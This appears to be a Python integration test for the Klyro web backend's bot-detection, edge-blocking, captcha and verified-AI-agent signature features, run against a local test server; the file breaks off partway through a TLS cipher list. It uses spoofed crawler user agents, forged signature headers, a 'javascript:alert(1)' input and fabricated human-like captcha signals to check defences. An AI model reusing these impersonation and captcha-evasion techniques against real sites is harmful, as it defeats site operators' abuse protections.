import base64
import hashlib
import hmac
import http.client
import json
import os
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


binary, migrations, web_directory = sys.argv[1:4]


def request(base, path, method="GET", body=None, token=None):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=3) as response:
            return response.status, json.loads(response.read())
    except urllib.error.HTTPError as error:
        return error.code, json.loads(error.read())


def raw_request(base, path, method="GET", body=None, headers=None):
    data = None if body is None else json.dumps(body).encode()
    request_headers = {"User-Agent": "Python-urllib/3.12"}
    if body is not None:
        request_headers["Content-Type"] = "application/json"
    if headers:
        request_headers.update(headers)
    req = urllib.request.Request(
        base + path, data=data, headers=request_headers, method=method
    )
    try:
        with urllib.request.urlopen(req, timeout=3) as response:
            return response.status, response.read().decode(), response.headers
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode(), error.headers


def raw_bytes_request(base, path, method="POST", body=b"", headers=None):
    data = body if isinstance(body, bytes) else body.encode()
    request_headers = {"User-Agent": "Python-urllib/3.12"}
    if headers:
        request_headers.update(headers)
    req = urllib.request.Request(
        base + path, data=data, headers=request_headers, method=method
    )
    try:
        with urllib.request.urlopen(req, timeout=3) as response:
            return response.status, response.read().decode(), response.headers
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode(), error.headers


def http_raw(port, method, path, headers=None, body=None):
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout=3)
    connection.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
    for key, value in (headers or {}).items():
        connection.putheader(key, value)
    payload = None
    if body is not None:
        payload = json.dumps(body).encode()
        connection.putheader("Content-Type", "application/json")
        connection.putheader("Content-Length", str(len(payload)))
    connection.endheaders(payload)
    response = connection.getresponse()
    text = response.read().decode()
    response_headers = {key.lower(): value for key, value in response.getheaders()}
    status_code = response.status
    connection.close()
    return status_code, text, response_headers


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64url_json(value):
    return b64url(json.dumps(value, separators=(",", ":")).encode())


def openssl(args, data=None):
    return subprocess.run(
        ["openssl", *args], input=data, stdout=subprocess.PIPE,
        stderr=subprocess.PIPE, check=True,
    ).stdout


def der_to_raw_ecdsa(der, size=32):
    index = 1
    if der[index] & 0x80:
        index += 1 + (der[index] & 0x7F)
    else:
        index += 1
    assert der[index] == 0x02, der
    rlen = der[index + 1]
    r = der[index + 2:index + 2 + rlen]
    index += 2 + rlen
    assert der[index] == 0x02, der
    slen = der[index + 1]
    s = der[index + 2:index + 2 + slen]
    return r.lstrip(b"\x00").rjust(size, b"\x00") + s.lstrip(b"\x00").rjust(size, b"\x00")


def new_ed25519(key_dir, name):
    path = os.path.join(key_dir, name + ".pem")
    openssl(["genpkey", "-algorithm", "ED25519", "-out", path])
    public_der = openssl(["pkey", "-in", path, "-pubout", "-outform", "DER"])
    return path, b64url(public_der[-32:])


def sign_ed25519(path, message):
    with tempfile.NamedTemporaryFile(delete=False) as handle:
        handle.write(message)
        name = handle.name
    try:
        return openssl(["pkeyutl", "-sign", "-inkey", path, "-rawin", "-in", name])
    finally:
        os.unlink(name)


def new_p256(key_dir, name):
    path = os.path.join(key_dir, name + ".pem")
    openssl(["ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", path])
    public_der = openssl(["ec", "-in", path, "-pubout", "-outform", "DER"])
    point = public_der[-64:]
    return path, {"kty": "EC", "crv": "P-256", "x": b64url(point[:32]),
                  "y": b64url(point[32:])}


def sign_es256(path, message):
    return der_to_raw_ecdsa(openssl(["dgst", "-sha256", "-sign", path], message))


def new_rsa(key_dir, name):
    path = os.path.join(key_dir, name + ".pem")
    openssl(["genrsa", "-out", path, "2048"])
    modulus_line = openssl(["rsa", "-in", path, "-noout", "-modulus"]).decode().strip()
    modulus = bytes.fromhex(modulus_line.split("=", 1)[1])
    return path, {"kty": "RSA", "n": b64url(modulus), "e": b64url(b"\x01\x00\x01")}


def sign_ps384(path, message):
    return openssl([
        "dgst", "-sha384", "-sigopt", "rsa_padding_mode:pss",
        "-sigopt", "rsa_pss_saltlen:digest", "-sigopt", "rsa_mgf1_md:sha384",
        "-sign", path,
    ], message)


def ec_thumbprint(jwk):
    canonical = ('{"crv":"P-256","kty":"EC","x":"%s","y":"%s"}' %
                 (jwk["x"], jwk["y"])).encode()
    return b64url(hashlib.sha256(canonical).digest())


def signed_headers(ua, key_path, host="klyro.test", key_id="smoke-ed-key",
                   created=None, expires=None, signature_agent="https://agent.bot.goog"):
    now = int(time.time()) if created is None else created
    expires_at = now + 300 if expires is None else expires
    label = "sig1"
    inner = ('("@authority" "signature-agent";key="%s");created=%d;expires=%d;'
             'keyid="%s";tag="web-bot-auth"') % (label, now, expires_at, key_id)
    signature_base = ('"@authority": %s\n'
                      '"signature-agent";key="%s": "%s"\n'
                      '"@signature-params": %s') % (host, label, signature_agent, inner)
    signature = sign_ed25519(key_path, signature_base.encode())
    return {
        "User-Agent": ua,
        "Host": host,
        "Signature-Agent": '%s="%s"' % (label, signature_agent),
        "Signature-Input": label + "=" + inner,
        "Signature": label + "=:" + base64.b64encode(signature).decode() + ":",
    }


def make_poppy_headers(root_path, root_key_id, delegated_path, delegated_jwk, client_id,
                       agent_ua, htu, method="GET", issued_at=None, root_algorithm="ES256",
                       host="klyro.test"):
    now = int(time.time()) if issued_at is None else issued_at
    delegation_input = b64url_json({
        "alg": root_algorithm, "typ": "poppy-delegation+jwt", "kid": root_key_id,
    }) + "." + b64url_json({
        "iss": client_id, "cnf": {"jwk": delegated_jwk}, "iat": now, "exp": now + 3600,
        "jti": "smoke-delegation-1",
    })
    if root_algorithm == "ES256":
        delegation_signature = sign_es256(root_path, delegation_input.encode())
    else:
        delegation_signature = sign_ps384(root_path, delegation_input.encode())
    delegation_token = delegation_input + "." + b64url(delegation_signature)
    session_input = b64url_json({
        "typ": "poppy-session+jwt", "alg": "ES256", "kid": ec_thumbprint(delegated_jwk),
        "poppy_dlg": delegation_token,
    }) + "." + b64url_json({
        "iss": client_id, "aud": "https://klyro.test", "sid": "smoke-session-01",
        "sub": "smoke-user-01", "htm": method, "htu": htu, "iat": now,
        "jti": "smoke-session-jti-01",
    })
    session_token = session_input + "." + b64url(sign_es256(delegated_path, session_input.encode()))
    return {
        "User-Agent": agent_ua,
        "Host": host,
        "Poppy-Session": session_token,
        "Poppy-Version": "1.0",
    }


fake_googlebot_ua = (
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
)
clean_browser_ua = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36 KlyroSmokeClean/1.0"
)
no_hints_browser_ua = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36 KlyroSmokeNoHints/1.0"
)
captcha_browser_ua = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36"
)


def captcha_signals(challenge, action, bot=False):
    signals = {
        "client": "web",
        "invisible": False,
        "meta": {
            "siteKey": "klyro-web",
            "action": action,
            "challengeNonce": challenge["nonce"],
            "timestamp": int(time.time() * 1000),
            "userAgent": captcha_browser_ua,
            "languages": ["en-US", "en"],
            "screen": "1920x1080",
            "viewport": "1366x768",
            "timezone": "UTC",
        },
        "environment": {
            "webdriver": False,
            "automationGlobals": [],
            "platform": "Win32",
            "plugins": 5,
            "hardwareConcurrency": 8,
            "deviceMemory": 8,
            "touchPoints": 0,
            "languageCount": 2,
            "canvasStable": True,
            "dpr": 1,
        },
        "behavioral": {
            "pointerMoves": 38,
            "pointerDistance": 940.5,
            "pointerDuration": 2100,
            "straightness": 0.74,
            "directionChanges": 15,
            "maxSpeed": 980,
            "clickCount": 1,
            "clickTrusted": True,
            "clickDuration": 85,
            "keydowns": 6,
            "minKeyInterval": 110,
            "pasteEvents": 0,
            "programmaticInputs": 0,
            "scrollEvents": 0,
            "touchEvents": 0,
        },
        "temporal": {"elapsedMs": 3200, "visibilityChanges": 0, "focusChanges": 1, "hiddenMs": 0},
    }
    if bot:
        signals["meta"]["userAgent"] = (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
            "HeadlessChrome/131.0.0.0 Safari/537.36"
        )
        signals["environment"].update({
            "webdriver": True,
            "automationGlobals": ["cdc_adoQpoasnfa76pfcZLmcfl_Array"],
        })
        signals["behavioral"].update({
            "pointerMoves": 20,
            "pointerDistance": 900.0,
            "directionChanges": 0,
            "straightness": 1.0,
            "maxSpeed": 24000,
            "clickDuration": 2,
        })
        signals["temporal"]["elapsedMs"] = 400
    return signals


def captcha_solve(base, action, mode="checkbox", site_key="klyro-web", bot=False):
    headers = {"User-Agent": captcha_browser_ua}
    status, challenge_text, _ = raw_request(
        base, "/api/v1/captcha/challenge?siteKey=" + urllib.parse.quote(site_key),
        headers=headers,
    )
    assert status == 200, (status, challenge_text)
    challenge = json.loads(challenge_text)
    signals = captcha_signals(challenge, action, bot=bot)
    if mode == "invisible":
        signals["invisible"] = True
    signals_json = json.dumps(signals, separators=(",", ":"))
    signals_hash = hashlib.sha256(signals_json.encode()).hexdigest()
    target = "0" * challenge["difficulty"]
    nonce = 0
    while True:
        digest = hashlib.sha256(
            (challenge["prefix"] + ":" + signals_hash + ":" + str(nonce)).encode()
        ).hexdigest()
        if digest.startswith(target):
            break
        nonce += 1
    time.sleep(challenge.get("minAgeMs", 0) / 1000.0 + 0.05)
    body = {
        "siteKey": site_key,
        "action": action,
        "signals": signals,
        "signalsJson": signals_json,
        "powSolution": {
            "challengeId": challenge["challengeId"],
            "nonce": nonce,
            "hash": digest,
            "signalsHash": signals_hash,
        },
        "powTiming": {"duration": 90, "iterations": nonce + 1, "difficulty": challenge["difficulty"]},
    }
    endpoint = "/api/v1/captcha/score" if mode == "invisible" else "/api/v1/captcha/verify"
    status, response_text, _ = raw_request(base, endpoint, "POST", body=body, headers=headers)
    payload = json.loads(response_text)
    return status, payload, challenge, signals_json, signals_hash


def captcha_token(base, action, mode="checkbox"):
    status, payload, _, _, _ = captcha_solve(base, action, mode=mode)
    assert status == 200 and payload.get("success") is True and payload.get("token"), (status, payload)
    return payload["token"]


with socket.socket() as sock:
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
base = "http://127.0.0.1:" + str(port)

with tempfile.TemporaryDirectory(prefix="klyro-backend-test-") as data_dir:
    environment = os.environ.copy()
    environment.pop("KLYRO_PORT", None)
    environment["PORT"] = str(port)
    environment["KLYRO_TRUST_FETCH"] = "0"
    environment["EDGE_TELEMETRY_SECRET"] = "smoke-edge-telemetry-secret"
    environment["KLYRO_WEBHOOK_ALLOW_PRIVATE"] = "1"
    process = subprocess.Popen(
        [
            binary,
            "--host", "127.0.0.1",
            "--database", os.path.join(data_dir, "test.sqlite"),
            "--migrations", migrations,
            "--asset-directory", os.path.join(data_dir, "assets"),
            "--web-directory", web_directory,
            "--public-base-url", "https://klyro.test",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        env=environment,
    )
    try:
        for _ in range(100):
            if process.poll() is not None:
                raise RuntimeError(process.stderr.read().decode())
            try:
                status, _ = request(base, "/health")
                if status == 200:
                    break
            except (OSError, TimeoutError):
                time.sleep(0.05)
        else:
            raise RuntimeError("Backend did not become healthy")

        bot_script_tag = '<script async src="/bot-detection.js"></script>'
        for page_path, page_title in (
            ("/", "Klyro | Play and create worlds"),
            ("/compare", "Roblox vs Klyro | Feature comparison"),
        ):
            with urllib.request.urlopen(base + page_path, timeout=3) as response:
                page = response.read().decode()
                assert response.headers.get_content_type() == "text/html", response.headers
                assert "<title>" + page_title + "</title>" in page
                assert page.count(bot_script_tag) == 1, page_path
                assert page.index(bot_script_tag) < page.index("</head>"), page_path
                if page_path == "/compare":
                    assert "Klyro today" in page

        with urllib.request.urlopen(base + "/bot-detection.js", timeout=3) as response:
            script = response.read().decode()
            assert response.headers.get_content_type() == "text/javascript", response.headers
            assert "Klyro Bot Detection" in script
            assert "/api/v1/edge/clearance" in script

        status, payload = request(base, "/api/v1")
        assert status == 200, (status, payload)
        assert payload["edgeSensor"]["clearance"] == "/api/v1/edge/clearance", payload
        assert payload["verifiedAgents"]["overview"] == (
            "/api/v1/admin/verified-agents/overview"
        ), payload
        assert payload["verifiedAgents"]["handshakes"] == (
            "/api/v1/admin/verified-agents/handshakes"
        ), payload

        status, robots, _ = raw_request(base, "/robots.txt")
        assert status == 200 and "User-agent: *" in robots, (status, robots)
        assert "Sitemap:" in robots and "/sitemap.xml" in robots, robots
        status, sitemap, _ = raw_request(base, "/sitemap.xml")
        assert status == 200 and "<urlset" in sitemap, (status, sitemap)
        assert "/compare</loc>" in sitemap, sitemap

        status, page, _ = raw_request(base, "/", headers={
            "User-Agent": clean_browser_ua,
            "Accept": "text/html",
            "Sec-CH-UA": '"Chromium";v="131", "Google Chrome";v="131"',
        })
        assert status == 200 and "Klyro | Play and create worlds" in page, status

        status, page, _ = raw_request(base, "/", headers={
            "User-Agent": no_hints_browser_ua,
            "Accept": "text/html",
        })
        assert status == 200 and "Klyro | Play and create worlds" in page, status

        status, page, _ = raw_request(base, "/robots.txt", headers={
            "User-Agent": fake_googlebot_ua,
        })
        assert status == 200, status

        for username in ("first_player", "second_player"):
            status, _ = request(
                base, "/api/v1/auth/signup", "POST",
                {"username": username, "password": "test-password-123"},
            )
            assert status == 201, (status, username)

        tokens = []
        user_ids = []
        for username in ("first_player", "second_player"):
            status, payload = request(
                base, "/api/v1/auth/login", "POST",
                {"username": username, "password": "test-password-123"},
            )
            assert status == 200 and payload.get("token"), (status, payload)
            tokens.append(payload["token"])
            user_ids.append(payload["id"])

        bot_session = "smokeBotSession0001"
        status, payload = request(base, "/api/v1/admin/bot/detections", token=tokens[0])
        assert status == 403, (status, payload)
        status, payload = request(base, "/api/v1/admin/edge/requests", token=tokens[0])
        assert status == 403, (status, payload)

        status, payload = request(base, "/api/v1/bot/heartbeat", "POST", {
            "sessionId": bot_session,
            "page": "/",
            "referrerOrigin": "https://chatgpt.com",
            "landingPath": "/?utm_source=chatgpt",
        })
        assert status == 200 and payload.get("aiPlatform") == "ChatGPT", (status, payload)
        status, payload = request(base, "/api/v1/bot/heartbeat", "POST", {
            "sessionId": bot_session,
            "page": "/",
        })
        assert status == 200 and payload.get("aiPlatform") == "", (status, payload)
        status, payload = request(base, "/api/v1/bot/heartbeat", "POST", {
            "sessionId": bot_session,
            "page": "/",
            "referrerOrigin": "javascript:alert(1)",
        })
        assert status == 400, (status, payload)

        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": bot_session,
            "phase": "initial",
            "page": "/",
            "flags": ["webgl_unavailable", "iframe_other_mismatch"],
        })
        assert status == 200 and payload.get("score") == 0, (status, payload)
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": bot_session,
            "phase": "initial",
            "page": "/",
            "flags": ["webdriver"],
            "signals": {"userAgent": "smoke test"},
        })
        assert status == 200 and payload.get("score") == 40, (status, payload)
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": bot_session,
            "phase": "behavioral",
            "page": "/",
            "flags": ["webdriver", "webgl_software"],
            "signals": {"userAgent": "smoke test", "fingerprint": "abc"},
        })
        assert status == 200 and payload.get("score") == 70, (status, payload)
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": bot_session,
            "phase": "initial",
            "page": "/",
            "flags": ["not_a_real_flag"],
        })
        assert status == 400, (status, payload)

        with sqlite3.connect(os.path.join(data_dir, "test.sqlite")) as admin_db:
            admin_db.execute(
                "UPDATE users SET role = 'admin' WHERE username = ?", ("first_player",)
            )

        status, payload = request(base, "/api/v1/admin/bot/detections", token=tokens[0])
        assert status == 200, (status, payload)
        matches = [item for item in payload["detections"]
                   if item["sessionId"] == bot_session]
        assert len(matches) == 1, matches
        assert matches[0]["score"] == 70 and matches[0]["phase"] == "behavioral", matches[0]
        assert matches[0]["flags"] == ["webdriver", "webgl_software"], matches[0]
        status, payload = request(base, "/api/v1/admin/bot/heartbeats", token=tokens[0])
        assert status == 200, (status, payload)
        heartbeat = next(item for item in payload["heartbeats"]
                         if item["sessionId"] == bot_session)
        assert heartbeat["aiPlatform"] == "ChatGPT", heartbeat
        status, payload = request(base, "/api/v1/admin/bot/summary", token=tokens[0])
        assert status == 200, (status, payload)
        assert payload["detectionsTotal"] == 1 and payload["detections24h"] == 1, payload
        assert payload["heartbeats24h"] == 1 and payload["lastHeartbeatAt"], payload
        assert any(item["platform"] == "ChatGPT" for item in payload["aiPlatforms"]), payload
        status, payload = request(base, "/api/v1/admin/bot/detections", token=tokens[1])
        assert status == 403, (status, payload)

        status, payload = request(base, "/api/v1/admin/edge/config", token=tokens[0])
        assert status == 200, (status, payload)
        assert payload["enabled"] is True and payload["mode"] == "monitor", payload
        assert payload["sampleRate"] == 100 and payload["protectedPaths"] == [], payload
        assert "/assets/" in payload["excludedPrefixes"], payload
        assert payload["disabledFlags"] == [], payload
        assert payload["agentExceptions"] == [], payload
        assert "ai_training" in payload["agentExceptionCategories"], payload
        assert payload["configCacheSeconds"] == 60, payload
        assert payload["flagWeights"]["scripted_http_client"] == 45, payload

        status, payload = request(
            base, "/api/v1/admin/edge/requests?limit=100", token=tokens[0]
        )
        assert status == 200, (status, payload)
        edge_rows = payload["requests"]
        googlebot_rows = [item for item in edge_rows
                          if item["userAgent"] == fake_googlebot_ua]
        assert len(googlebot_rows) == 1, googlebot_rows
        googlebot_row = googlebot_rows[0]
        assert googlebot_row["agent"] == "Googlebot", googlebot_row
        assert googlebot_row["flags"] == ["known_crawler_ua", "crawler_path"], googlebot_row
        assert googlebot_row["score"] >= 45, googlebot_row
        assert googlebot_row["verdict"] in (
            "pending", "agent_impersonation", "unverified_crawler"
        ), googlebot_row
        assert googlebot_row["action"] == "allow", googlebot_row
        assert googlebot_row["mode"] == "monitor", googlebot_row
        assert all(item["userAgent"] != clean_browser_ua for item in edge_rows), edge_rows
        no_hints_rows = [item for item in edge_rows
                         if item["userAgent"] == no_hints_browser_ua]
        assert len(no_hints_rows) == 1, no_hints_rows
        assert no_hints_rows[0]["flags"] == ["browser_without_client_hints"], no_hints_rows[0]
        assert no_hints_rows[0]["score"] == 35, no_hints_rows[0]
        robots_rows = [item for item in edge_rows
                       if item["path"] == "/robots.txt"
                       and item["userAgent"].startswith("Python-urllib")]
        assert len(robots_rows) >= 1, edge_rows
        assert "crawler_path" in robots_rows[0]["flags"], robots_rows[0]
        assert "scripted_http_client" in robots_rows[0]["flags"], robots_rows[0]
        assert all(not row_item["userAgent"].startswith("KlyroSmokeClean")
                   for row_item in edge_rows), edge_rows

        status, payload = request(base, "/api/v1/admin/edge/summary", token=tokens[0])
        assert status == 200, (status, payload)
        assert payload["enabled"] is True and payload["mode"] == "monitor", payload
        assert payload["requestsTotal"] >= len(edge_rows), payload
        assert payload["requests24h"] >= 1 and payload["requests7d"] >= 1, payload
        assert payload["scriptedClients24h"] >= 1, payload
        assert any(item["agent"] == "Googlebot" for item in payload["agents"]), payload
        assert payload["lastRequestAt"], payload

        for invalid_config in (
            {"mode": "block"},
            {"sampleRate": 101},
            {"protectedPaths": ["compare"]},
            {"excludedPrefixes": "assets"},
            {"disabledFlags": ["not_an_edge_flag"]},
            {"unknownField": True},
        ):
            status, payload = request(
                base, "/api/v1/admin/edge/config", "PUT", invalid_config, tokens[0]
            )
            assert status == 400, (status, invalid_config, payload)

        status, payload = request(
            base, "/api/v1/admin/edge/config", "PUT",
            {"mode": "monitor", "protectedPaths": ["/compare"]}, tokens[0],
        )
        assert status == 200 and payload["mode"] == "monitor", (status, payload)
        assert payload["protectedPaths"] == ["/compare"], payload

        status, page, _ = raw_request(base, "/compare")
        assert status == 200 and "Roblox vs Klyro" in page, status

        status, payload = request(
            base, "/api/v1/admin/edge/requests?limit=100", token=tokens[0]
        )
        assert status == 200, (status, payload)
        monitor_rows = [item for item in payload["requests"]
                        if item["path"] == "/compare" and item["action"] == "would_block"]
        assert len(monitor_rows) == 1, payload["requests"]
        assert "scripted_http_client" in monitor_rows[0]["flags"], monitor_rows[0]

        status, payload = request(
            base, "/api/v1/admin/edge/config", "PUT", {"mode": "enforce"}, tokens[0]
        )
        assert status == 200 and payload["mode"] == "enforce", (status, payload)
        assert payload["protectedPaths"] == ["/compare"], payload

        status, body, _ = raw_request(base, "/compare")
        assert status == 403 and "Verification required" in body, (status, body)

        status, payload = request(
            base, "/api/v1/admin/edge/requests?limit=100", token=tokens[0]
        )
        assert status == 200, (status, payload)
        blocked_rows = [item for item in payload["requests"]
                        if item["path"] == "/compare" and item["action"] == "blocked"]
        assert len(blocked_rows) == 1, payload["requests"]
        assert blocked_rows[0]["mode"] == "enforce", blocked_rows[0]
        assert blocked_rows[0]["score"] == 45, blocked_rows[0]

        status, body, _ = raw_request(
            base, "/api/v1/edge/clearance", "POST",
            {"sessionId": "smokeEdgeSession01", "flags": ["webdriver"]},
            headers={"User-Agent": clean_browser_ua},
        )
        assert status == 403, (status, body)
        status, body, _ = raw_request(
            base, "/api/v1/edge/clearance", "POST",
            {"sessionId": "smokeEdgeSession01", "flags": []},
            headers={"User-Agent": "curl/8.5.0",
                     "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors"},
        )
        assert status == 403, (status, body)
        status, body, _ = raw_request(
            base, "/api/v1/edge/clearance", "POST",
            {"sessionId": "smokeEdgeSession01", "flags": []},
            headers={"User-Agent": clean_browser_ua},
        )
        assert status == 403, (status, body)
        status, body, headers = raw_request(
            base, "/api/v1/edge/clearance", "POST",
            {"sessionId": "smokeEdgeSession01", "flags": []},
            headers={"User-Agent": clean_browser_ua,
                     "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors"},
        )
        assert status == 200, (status, body, headers)
        clearance_payload = json.loads(body)
        assert clearance_payload.get("cleared") is True, clearance_payload
        assert clearance_payload.get("expiresAt"), clearance_payload
        set_cookie = headers.get("Set-Cookie", "")
        cookie_pair = set_cookie.split(";", 1)[0]
        assert cookie_pair.startswith("klyro_edge_clearance="), set_cookie
        assert "HttpOnly" in set_cookie, set_cookie

        status, page, _ = raw_request(base, "/compare", headers={
            "User-Agent": clean_browser_ua,
            "Accept": "text/html",
            "Sec-CH-UA": '"Chromium";v="131", "Google Chrome";v="131"',
            "Cookie": cookie_pair,
        })
        assert status == 200 and "Roblox vs Klyro" in page, (status, page)

        status, payload = request(
            base, "/api/v1/admin/edge/requests?limit=100", token=tokens[0]
        )
        assert status == 200, (status, payload)
        allowed_rows = [item for item in payload["requests"]
                        if item["path"] == "/compare" and item["action"] == "allow"
                        and item["userAgent"] == clean_browser_ua
                        and item["flags"] == []]
        assert len(allowed_rows) == 1, payload["requests"]

        status, payload = request(base, "/api/v1/admin/edge/summary", token=tokens[0])
        assert status == 200, (status, payload)
        assert payload["mode"] == "enforce", payload
        assert payload["blocked24h"] == 1 and payload["wouldBlock24h"] == 1, payload
        assert payload["activeClearances"] == 1, payload

        status, payload = request(
            base, "/api/v1/admin/edge/config", "PUT",
            {"mode": "monitor", "protectedPaths": []}, tokens[0],
        )
        assert status == 200 and payload["mode"] == "monitor", (status, payload)
        assert payload["protectedPaths"] == [], payload

        # Klyro verified agents: signatures, delegated sessions, reports, handshakes.
        key_dir = os.path.join(data_dir, "keys")
        os.makedirs(key_dir, exist_ok=True)

        status, payload = request(
            base, "/api/v1/admin/verified-agents/overview", token=tokens[1]
        )
        assert status == 403, (status, payload)
        for report_path in (
            "/api/v1/admin/verified-agents/overview",
            "/api/v1/admin/verified-agents/agents",
            "/api/v1/admin/verified-agents/handshakes",
            "/api/v1/admin/verified-agents/detections",
            "/api/v1/admin/verified-agents/keys",
        ):
            status, payload = request(base, report_path, token=tokens[0])
            assert status == 200, (report_path, status, payload)
        status, payload = request(
            base, "/api/v1/admin/verified-agents/overview?period=1y", token=tokens[0]
        )
        assert status == 400, (status, payload)
        status, payload = request(
            base, "/api/v1/admin/verified-agents/detections?verdict=bogus", token=tokens[0]
        )
        assert status == 400, (status, payload)
        for invalid_config in (
            {"agentExceptions": "search"},
            {"agentExceptions": ["not_a_category"]},
            {"agentExceptions": ["search"] * 17},
        ):
            status, payload = request(
                base, "/api/v1/admin/edge/config", "PUT", invalid_config, tokens[0]
            )
            assert status == 400, (status, invalid_config, payload)

        gptbot_ua = "Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)"
        chatgpt_user_ua = (
            "Mozilla/5.0 (compatible; ChatGPT-User/1.2; +https://openai.com/chatgpt-user)"
        )
        claude_user_ua = "Mozilla/5.0 (compatible; Claude-User/1.0; +https://www.anthropic.com)"
        claude_bot_ua = "Mozilla/5.0 (compatible; ClaudeBot/1.0; +https://www.anthropic.com)"

        for invalid_key in (
            {"agent": "GPTBot", "keyId": "smoke-ed-key", "publicKey": "not-a-key"},
            {"agent": "NotAnAgent", "keyId": "smoke-ed-key", "publicKey": "AAAA"},
            {"agent": "GPTBot", "provider": "other", "keyId": "k", "publicKey": "AAAA"},
        ):
            status, payload = request(
                base, "/api/v1/admin/verified-agents/keys", "POST", invalid_key, tokens[0]
            )
            assert status == 400, (status, invalid_key, payload)
        ed_path, ed_public = new_ed25519(key_dir, "ed-gptbot")
        status, payload = request(base, "/api/v1/admin/verified-agents/keys", "POST", {
            "agent": "GPTBot", "keyId": "smoke-ed-key", "publicKey": ed_public,
        }, tokens[1])
        assert status == 403, (status, payload)
        status, payload = request(base, "/api/v1/admin/verified-agents/keys", "POST", {
            "agent": "GPTBot", "keyId": "smoke-ed-key", "publicKey": ed_public,
        }, tokens[0])
        assert status == 201 and payload.get("provider") == "webbotauth", (status, payload)

        valid_signed = signed_headers(gptbot_ua, ed_path)
        status, body, _ = raw_request(base, "/robots.txt", headers=valid_signed)
        assert status == 200 and "User-agent: *" in body, (status, body)

        forged_signed = dict(valid_signed)
        forged_signed["Signature-Agent"] = 'sig1="https://other.example"'
        status, body, _ = raw_request(base, "/robots.txt", headers=forged_signed)
        assert status == 200 and "User-agent: *" in body, (status, body)

        mismatched = dict(valid_signed)
        mismatched["User-Agent"] = claude_bot_ua
        status, body, _ = raw_request(base, "/robots.txt", headers=mismatched)
        assert status == 200, (status, body)

        poppy_client = "https://muse.smoke.test/agent.json"
        root_path, root_jwk = new_p256(key_dir, "poppy-root")
        delegated_path, delegated_jwk = new_p256(key_dir, "poppy-delegated")
        status, payload = request(base, "/api/v1/admin/verified-agents/keys", "POST", {
            "provider": "poppy", "agent": "ChatGPT-User", "clientId": poppy_client,
            "keyId": "root-es256", "publicKey": root_jwk,
        }, tokens[0])
        assert status == 201 and payload.get("algorithm") == "ES256", (status, payload)
        privates = dict(root_jwk)
        privates["d"] = "AAAA"
        status, payload = request(base, "/api/v1/admin/verified-agents/keys", "POST", {
            "provider": "poppy", "agent": "ChatGPT-User", "clientId": poppy_client,
            "keyId": "root-private", "publicKey": privates,
        }, tokens[0])
        assert status == 400, (status, payload)

        poppy_headers = make_poppy_headers(
            root_path, "root-es256", delegated_path, delegated_jwk, poppy_client,
            chatgpt_user_ua, "https://klyro.test/compare",
        )
        status, body, _ = raw_request(base, "/compare", headers=poppy_headers)
        assert status == 200 and "Roblox vs Klyro" in body, (status, body)
        stale_poppy = make_poppy_headers(
            root_path, "root-es256", delegated_path, delegated_jwk, poppy_client,
            chatgpt_user_ua, "https://klyro.test/compare",
            issued_at=int(time.time()) - 600,
        )
        status, body, _ = raw_request(base, "/compare", headers=stale_poppy)
        assert status == 200, (status, body)

        rsa_path, rsa_jwk = new_rsa(key_dir, "poppy-rsa")
        rsa_client = "https://muse-rsa.smoke.test/agent.json"
        status, payload = request(base, "/api/v1/admin/verified-agents/keys", "POST", {
            "provider": "poppy", "agent": "Claude-User", "clientId": rsa_client,
            "keyId": "root-ps384", "publicKey": rsa_jwk,
        }, tokens[0])
        assert status == 201 and payload.get("algorithm") == "PS384", (status, payload)
        rsa_delegated_path, rsa_delegated_jwk = new_p256(key_dir, "poppy-rsa-delegated")
        rsa_poppy = make_poppy_headers(
            rsa_path, "root-ps384", rsa_delegated_path, rsa_delegated_jwk, rsa_client,
            claude_user_ua, "https://klyro.test/robots.txt", root_algorithm="PS384",
        )
        status, body, _ = raw_request(base, "/robots.txt", headers=rsa_poppy)
        assert status == 200 and "User-agent: *" in body, (status, body)

        status, payload = request(base, "/api/v1/admin/verified-agents/keys", token=tokens[0])
        assert status == 200, (status, payload)
        assert any(item["provider"] == "webbotauth" and item["keyId"] == "smoke-ed-key"
                   and item["source"] == "manual" for item in payload["keys"]), payload
        assert any(item["provider"] == "poppy" and item["keyId"] == "root-es256"
                   and item["algorithm"] == "ES256" for item in payload["keys"]), payload

        # Browser-claimed handshakes from the trusted edge telemetry.
        browser_ciphers = ":".join([
            "TLS_AES_128_GCM_SHA256", "TLS_AES_256_GCM_SHA384",
            "TLS_CHACHA20_POLY1305_SHA256",
            "TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256",
            "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256",
            "TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384",
            "TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384",
            "TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256",
